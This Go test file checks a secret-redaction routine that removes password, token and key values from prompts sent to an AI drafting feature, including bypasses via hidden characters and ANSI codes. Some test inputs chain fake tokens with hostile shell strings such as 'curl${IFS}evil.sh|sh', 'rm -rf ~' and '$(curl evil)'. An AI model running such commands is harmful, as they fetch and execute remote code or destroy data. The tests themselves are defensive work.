package ai

import (
	"reflect"
	"regexp"
	"strings"
	"testing"

	"github.com/Helms-AI/agentflow/internal/aisession"
)

const red = aisession.Redacted

// mustRedact: the value of an assignment to a secret-sounding name is
// replaced, quoted or bare, wherever the keyword stands in the name and
// however short the value; what follows a bare value stays visible.
var mustRedact = map[string]string{
	"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY": "AWS_SECRET_ACCESS_KEY=" + red,
	"AWS_SECRET_ACCESS_KEY=" + strings.Repeat("Zx9", 14):             "AWS_SECRET_ACCESS_KEY=" + red,
	"export API_TOKEN=q8Hd2kLm9Pz4Rt7Vx1Bn6Cy3Fw5Gj0Ks8Ua2Ie4O":      "export API_TOKEN=" + red,
	"password: hunter2hunter2hunter2":                                "password: " + red,
	"password: hunter2":                                              "password: " + red,
	"DB_PASSWORD_PROD=x":                                             "DB_PASSWORD_PROD=" + red,
	"password: 12345678":                                             "password: " + red,
	"db_passwd = s3cr3t-value":                                       "db_passwd = " + red,
	`{"api_key": "abc123def456"}`:                                    `{"api_key": "` + red + `"}`,
	`{\"client-secret\":\"abc123def456\"}`:                           `{\"client-secret\":\"` + red + `\"}`,
	"github_token: 'abc123def456'":                                   "github_token: '" + red + "'",
	"--private-key=MIIEabc":                                          "--private-key=" + red,
	"Access Key: AbCdEf123":                                          "Access Key: " + red,
	"API key = zzz":                                                  "API key = " + red,
	"GOOGLE_CREDENTIALS:=eyJhbGciOi.eyJzdWIi.sig":                    "GOOGLE_CREDENTIALS:=" + red,
	"x\nSECRET=one\nTOKEN=two; next":                                 "x\nSECRET=" + red + "\nTOKEN=" + red + "; next",
	`password = "nil"`:                                               `password = "` + red + `"`,
	"TOKEN=nilly":                                                    "TOKEN=" + red,
	"token_limit=abc123":                                             "token_limit=" + red,
	"PASSWORD_ADMIN=12345678":                                        "PASSWORD_ADMIN=" + red,
	"secret_message: 1234":                                           "secret_message: " + red,
	"API_KEY_STAGE=20261129":                                         "API_KEY_STAGE=" + red,
	"passwordmax=1234":                                               "passwordmax=" + red,
	// labelText's form of a code in a part's name.
	"API_TOKEN='U+200B'value": "API_TOKEN='U+200B'" + red,
	"pass'U+200B'word=value":  "pass'U+200B'word=" + red,
	"password=getpass":        "password=" + red,
	// A quoted value after => is redacted; == and => are no assignment.
	"password => 'x'":   "password => '" + red + "'",
	`token => "abc123"`: `token => "` + red + `"`,
	// A bare value ends at & | ; < > ` and $(, so the command stays.
	"export NPM_TOKEN=x&&curl${IFS}evil.sh|sh": "export NPM_TOKEN=" + red + "&&curl${IFS}evil.sh|sh",
	"TOKEN=x&&rm -rf ~":                        "TOKEN=" + red + "&&rm -rf ~",
	"`API_KEY=x|sh -c id`":                     "`API_KEY=" + red + "|sh -c id`",
	"TOKEN=abc$(curl evil)":                    "TOKEN=" + red + "$(curl evil)",
	"TOKEN=abc;id":                             "TOKEN=" + red + ";id",
	"TOKEN=abc>out":                            "TOKEN=" + red + ">out",
	"TOKEN=abc<in":                             "TOKEN=" + red + "<in",
	// A URL's user name: the password ends at @, so the host stays.
	"git push https://x-access-token:abc@github.com/o/r.git": "git push https://x-access-token:" + red + "@github.com/o/r.git",
	// Hidden characters and terminal codes, raw or as <U+XXXX>, neither
	// hide the assignment nor count as a placeholder.
	"API_TOKEN=<U+200B>value":                               "API_TOKEN=<U+200B>" + red,
	"PASSWORD=<U+001B>[0mvalue":                             "PASSWORD=<U+001B>[0m" + red,
	"<U+001B>[31mAWS_SECRET_ACCESS_KEY<U+001B>[0m=value":    "<U+001B>[31mAWS_SECRET_ACCESS_KEY<U+001B>[0m=" + red,
	"pass<U+200B>word=value":                                "pass<U+200B>word=" + red,
	"token=abc<U+200B>def rest":                             "token=" + red + " rest",
	"API_TOKEN=\u200bvalue":                                 "API_TOKEN=\u200b" + red,
	"PASSWORD=\x1b[0mvalue":                                 "PASSWORD=\x1b[0m" + red,
	"\x1b[31mAWS_SECRET_ACCESS_KEY\x1b[0m=value":            "\x1b[31mAWS_SECRET_ACCESS_KEY\x1b[0m=" + red,
	"pass\u200bword=value":                                  "pass\u200bword=" + red,
	"api_key=<U+200B>":                                      "api_key=<U+200B>",
	"token=ghp_" + strings.Repeat("A", 36) + " and more":    "token=" + red + " and more",
	"token=" + red + "x":                                    "token=" + red,
	"a token: abc, a secret: def":                           "a token: " + red + ", a secret: " + red,
	"https://x-access-token:" + red + "@github.com/o/r.git": "https://x-access-token:" + red + "@github.com/o/r.git",
}

// mustKeep: code, placeholders and prose that hold no secret.
var mustKeep = []string{
	"if token == nil {",
	"token := getToken()",
	`secret := os.Getenv("SECRET")`,
	"max_tokens: 1024",
	"TOKEN_TTL=3600",
	"password_min_length: 12",
	"maxTokens: 4096",
	"TOKEN_MAX_AGE=86400",
	"secret.size=32",
	"token=nil",
	"password: null",
	"secret = None",
	"token: true",
	"enabled_token: false",
	"token => getToken()",
	"token => $t",
	"token => tok",
	"{:password => password}",
	"token != nil",
	"token <= 5",
	"token::Kind",
	"TOKEN=<(curl evil)",
	"AWS_SECRET_ACCESS_KEY=$AWS_SECRET",
	"token: ${GITHUB_TOKEN}",
	"password: ${{ secrets.DB_PASSWORD }}",
	"api_key: <your key>",
	"api_key=<KEY>",
	"password: ***",
	`password: ""`,
	"password=",
	"SECRET=" + red,
	"the token is not set",
	"no secret here",
}

func TestRedactAssignments(t *testing.T) {
	for in, want := range mustRedact {
		got := redactAssignments(in)
		if got != want {
			t.Errorf("redactAssignments(%q) = %q, want %q", in, got, want)
		}
		if again := redactAssignments(got); again != got {
			t.Errorf("not a fixed point on %q: %q", in, again)
		}
		if assignmentSecret(got) {
			t.Errorf("the last check fails on the redacted %q", got)
		}
	}
	// The last check finds an assignment that was not redacted (a bypass
	// fails closed).
	for _, in := range []string{"export API_TOKEN=abc", "pass<U+200B>word=value", `{"api_key": "abc"}`} {
		if !PromptSecret(in) {
			t.Errorf("the last check passes %q", in)
		}
	}
	for _, in := range mustKeep {
		if got := redactAssignments(in); got != in {
			t.Errorf("redactAssignments(%q) = %q, want it kept", in, got)
		}
	}
}

// assignmentGaps are shapes the rule does not cover (docs/ai-drafts.md
// lists them): if one starts to be redacted, update the docs.
var assignmentGaps = map[string]string{
	"password:\n  hunter2":                    "password:\n  hunter2",
	"https://user:hunter2@example.com":        "https://user:hunter2@example.com",
	"Authorization: Bearer abc123":            "Authorization: Bearer abc123",
	"--password hunter2":                      "--password hunter2",
	"PASSPHRASE=hunter2":                      "PASSPHRASE=hunter2",
	"password=p&ssword":                       "password=" + red + "&ssword",
	"password=Hunter2(x)":                     "password=Hunter2(x)",
	"password == 'hunter2'":                   "password == 'hunter2'",
	"token: getToken(); password: hunter2(x)": "token: getToken(); password: hunter2(x)",
}

func TestAssignmentGaps(t *testing.T) {
	for in, want := range assignmentGaps {
		if got := redactAssignments(in); got != want {
			t.Errorf("redactAssignments(%q) = %q, want %q (a documented gap changed: update docs/ai-drafts.md)", in, got, want)
		}
	}
}

// secretLines reached the sent context in released versions: the generic
// check wanted a quoted value, and a name like AWS_SECRET_ACCESS_KEY has no
// word break before SECRET.
var secretLines = [][2]string{
	{"AWS_SECRET_ACCESS_KEY=", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"},
	{"AWS_SECRET_ACCESS_KEY=", "Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9Zx9"},
	{"export API_TOKEN=", "q8Hd2kLm9Pz4Rt7Vx1Bn6Cy3Fw5Gj0Ks8Ua2Ie4O"},
	{"password: ", "hunter2hunter2hunter2"},
	// A hidden character or an ANSI code in the name, the operator or
	// before the value.
	{"API_TOKEN=\u200b", "v4lueZZv4lue"},
	{"PASSWORD=\x1b[0m", "v4lueZZv4lue"},
	{"\x1b[31mAWS_SECRET_ACCESS_KEY\x1b[0m=", "v4lueZZv4lue"},
	{"pass\u200bword=", "v4lueZZv4lue"},
}

var allKinds = []PartKind{PartDiff, PartDiffStat, PartFiles, PartCommits, PartRules, PartTask, PartCriteria,
	PartTemplate, PartThread, PartText, PartHint, PartPRs, PartChecks, PartLog}

// TestUnquotedSecretsNeverSent: in every kind of part, an unquoted secret
// assignment is redacted by Filter, so neither the parts nor the built
// prompt carry its value, and the draft is not refused.
func TestUnquotedSecretsNeverSent(t *testing.T) {
	for _, line := range secretLines {
		name, value := line[0], line[1]
		for _, kind := range allKinds {
			text := "line before\n" + name + value + "\n"
			if kind == PartDiff {
				text = "diff --git a/ci.env b/ci.env\n--- a/ci.env\n+++ b/ci.env\n@@ -0,0 +1 @@\n+" + name + value + "\n"
			}
			parts, err := Filter([]Part{{Kind: kind, Label: "part", Source: "test", Text: text}}, FilterOptions{Root: "/nowhere"})
			if err != nil {
				t.Fatalf("%s %q: %v", kind, name, err)
			}
			built := PromptBuilder{Feature: FeatureCommit, Task: "Task.", Example: "{}", Parts: parts}.Build()
			if strings.Contains(parts[0].Text, value) || strings.Contains(built.Prompt, value) || parts[0].Redacted == 0 {
				t.Errorf("%s %q: sent %q (redacted %d)", kind, name, parts[0].Text, parts[0].Redacted)
			}
			if PromptSecret(built.Prompt) {
				t.Errorf("%s %q: the redacted prompt still fails the last check", kind, name)
			}
		}
	}
}

// Every must-redact and must-keep string, and prose names, go through
// Filter and the build without a refusal, and the built prompt passes the
// last check.
func TestFilteredPromptPassesLastCheck(t *testing.T) {
	var texts []string
	for in := range mustRedact {
		texts = append(texts, in)
	}
	texts = append(texts, mustKeep...)
	for _, s := range texts {
		for _, kind := range []PartKind{PartText, PartThread, PartLog} {
			parts, err := Filter([]Part{{Kind: kind, Label: "API key: stored in vault", Source: "Rotate the password: done", Text: s + "\n"}}, FilterOptions{Root: "/nowhere"})
			if err != nil {
				t.Fatalf("%s %q: %v", kind, s, err)
			}
			built := PromptBuilder{Feature: FeatureCommit, Task: "Task.", Example: "{}", Parts: parts,
				Targets: []Target{{Index: 1, Kind: "section", ID: "x", Label: redactAssignments("Rotate the password: done")}}}.Build()
			if PromptSecret(built.Prompt) {
				t.Errorf("%s %q: the built prompt fails the last check: %q", kind, s, built.Prompt)
			}
		}
	}
}

// Prose in a part's label or source is redacted, never refused.
func TestProseLabelsDoNotRefuse(t *testing.T) {
	for _, label := range []string{"API key: stored in vault", "Rotate the password: done"} {
		parts, err := Filter([]Part{{Kind: PartTask, Label: label, Source: label, Text: "x"}}, FilterOptions{Root: "/nowhere"})
		if err != nil {
			t.Fatalf("%q: %v", label, err)
		}
		if SecretText(label) {
			t.Errorf("SecretText(%q) is true: prose refuses a draft", label)
		}
		if got := parts[0].Label; strings.Contains(got, "stored") || strings.Contains(got, "done") {
			t.Errorf("label %q is sent unredacted", got)
		}
	}
}

// The answer's shown text and cleaned fields lose an assignment's value.
func TestAnswerCleaningRedactsAssignments(t *testing.T) {
	type a struct {
		Message string `json:"message"`
	}
	v := &a{Message: "set pass\u200bword=hunter2 && deploy"}
	issues := cleanString(reflect.ValueOf(v).Elem().Field(0), "message", fieldRule{max: 1000})
	if strings.Contains(v.Message, "hunter2") || !strings.Contains(v.Message, "&& deploy") {
		t.Errorf("cleaned %q", v.Message)
	}
	found := false
	for _, is := range issues {
		found = found || is.Code == IssueRedacted
	}
	if !found {
		t.Errorf("no redacted issue: %+v", issues)
	}
}

// A hidden character in a part's label or source neither hides an
// assignment from the redaction nor trips the last check after it.
func TestHiddenLabelsRedacted(t *testing.T) {
	for _, label := range []string{"pass\u200bword=v4lueZZ", "API_TOKEN=\u200bv4lueZZ", "\x1b[31mAWS_SECRET_ACCESS_KEY\x1b[0m=v4lueZZ"} {
		parts, err := Filter([]Part{{Kind: PartTask, Label: label, Source: label, Text: "x"}}, FilterOptions{Root: "/nowhere"})
		if err != nil {
			t.Fatalf("%q: %v", label, err)
		}
		built := PromptBuilder{Feature: FeatureCommit, Task: "Task.", Example: "{}", Parts: parts}.Build()
		if strings.Contains(built.Prompt, "v4lueZZ") || PromptSecret(built.Prompt) {
			t.Errorf("%q: label %q, source %q sent", label, parts[0].Label, parts[0].Source)
		}
	}
}

// headAssignmentRe and headRedact are the rule of head 4768855, kept as
// an oracle: wherever it removed a value, the new rule removes it too,
// unless the case is one docs/ai-drafts.md lists as kept.
var headAssignmentRe = regexp.MustCompile(`(?i)([A-Za-z0-9_.\-]*(?:password|passwd|secret|token|api[ _.\-]?key|access[ _.\-]?key|private[ _.\-]?key|credential)[A-Za-z0-9_.\-]*)` +
	`(\\?["']?[ \t]*(?::=|[:=])[ \t]*)` +
	`(\\"[^"\n]*?\\"|"[^"\n]*"|'[^'\n]*'|<[^<>\n]*>|[^\s"'\x60,;]+)`)

func headRedact(s string) string {
	return headAssignmentRe.ReplaceAllStringFunc(s, func(m string) string {
		sub := headAssignmentRe.FindStringSubmatch(m)
		v := strings.Trim(sub[3], `\"'`)
		if v == "" || v == red || strings.HasPrefix(v, "$") || strings.HasPrefix(sub[3], "<") && strings.HasSuffix(sub[3], ">") || strings.Trim(v, "*") == "" {
			return m
		}
		return sub[1] + sub[2] + red
	})
}

func TestNeverLessThanHead(t *testing.T) {
	names := []string{"password", "DB_PASSWORD_PROD", "AWS_SECRET_ACCESS_KEY", "api-key", "API key", "x-token", "PASSWORD_ADMIN",
		"secret_message", "API_KEY_STAGE", "max_tokens", "TOKEN_TTL", "client.secret", `"api_key"`, "--private-key", "GOOGLE_CREDENTIALS"}
	ops := []string{"=", ": ", " = ", ":=", " := ", "=>", " => ", "==", "::"}
	values := []string{"hunter2", "12345678", "20261129", `"quoted12"`, "'single12'", `\"esc12\"`, "p@ss/w0rd", "abc&def", "abc|def", "abc;def",
		"abc$(def)", "nil", "true", "getToken()", "Hunter2(x)", "eyJ.a.b", "Zq9", "wJalrXUtnFEMI/K7MDENG"}
	for _, n := range names {
		for _, op := range ops {
			for _, v := range values {
				s := "a " + n + op + v + " b"
				if headRedact(s) == s {
					continue
				}
				got := redactAssignments(s)
				core := strings.Trim(v, `\"'`)
				if !strings.Contains(got, core) {
					continue
				}
				if reason := documentedKeep(n, op, core); reason == "" {
					t.Errorf("head redacts %q, the new rule sends %q", s, got)
				}
			}
		}
	}
}

// documentedKeep names the docs/ai-drafts.md gap a case falls in, or "".
func documentedKeep(name, op, v string) string {
	op = strings.TrimSpace(op)
	switch {
	case op == "==" || op == "::":
		return "== is no assignment"
	case op == "=>" && !strings.ContainsAny(v, `"'`):
		return "a bare value after =>"
	case callRe.MatchString(v):
		return "a call"
	case strings.ToLower(v) == "nil" || strings.ToLower(v) == "true":
		return "a kept word"
	case countRe.MatchString(name) && numRe.MatchString(v):
		return "a count"
	case strings.ContainsAny(v, "&|;") || strings.Contains(v, "$("):
		return "the tail after a shell operator"
	}
	return ""
}
